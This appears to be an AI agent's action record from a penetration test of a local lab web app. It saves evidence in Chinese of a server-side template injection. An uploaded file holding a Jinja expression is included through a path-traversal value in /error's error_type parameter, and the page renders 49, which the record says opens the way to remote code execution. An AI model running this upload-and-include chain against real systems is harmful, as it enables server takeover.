# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体: http://127.0.0.1:32931/error 与 /update_profile. 动作: POST /update_profile (multipart, image_profile=@poc.html, filename=poc.html) 将内容 `{{7*7}}` 写入 static/images/poc.html (GET /static/images/poc.html 返回原文); 再 GET /error?error_type=../images/poc.html\u0026error_message=x. 观测: HTTP 200, 页面 error-content 处输出 \"49\" (对照: 纯文本文件 images/pp.html 上传后同样被包含, 输出 \"PLAINTEXTONLY\"; 未上传的 ../images/tplpoc.html 亦输出 49). 补充: /static/templates/not_implemented.html 返回 200, 证明模板加载根为 static/templates, 而路径校验仅要求落在 static 目录内, 因此 ../images/\u003cfile\u003e 越出模板根仍被接受. 控制含义: 存在文件上传 + Jinja 动态模板包含组合导致的 SSTI, 可执行任意 Jinja 表达式 → RCE/文件读取.","evidence_id":"ssti-error-type-upload-include","tool_name":"bash"}
```

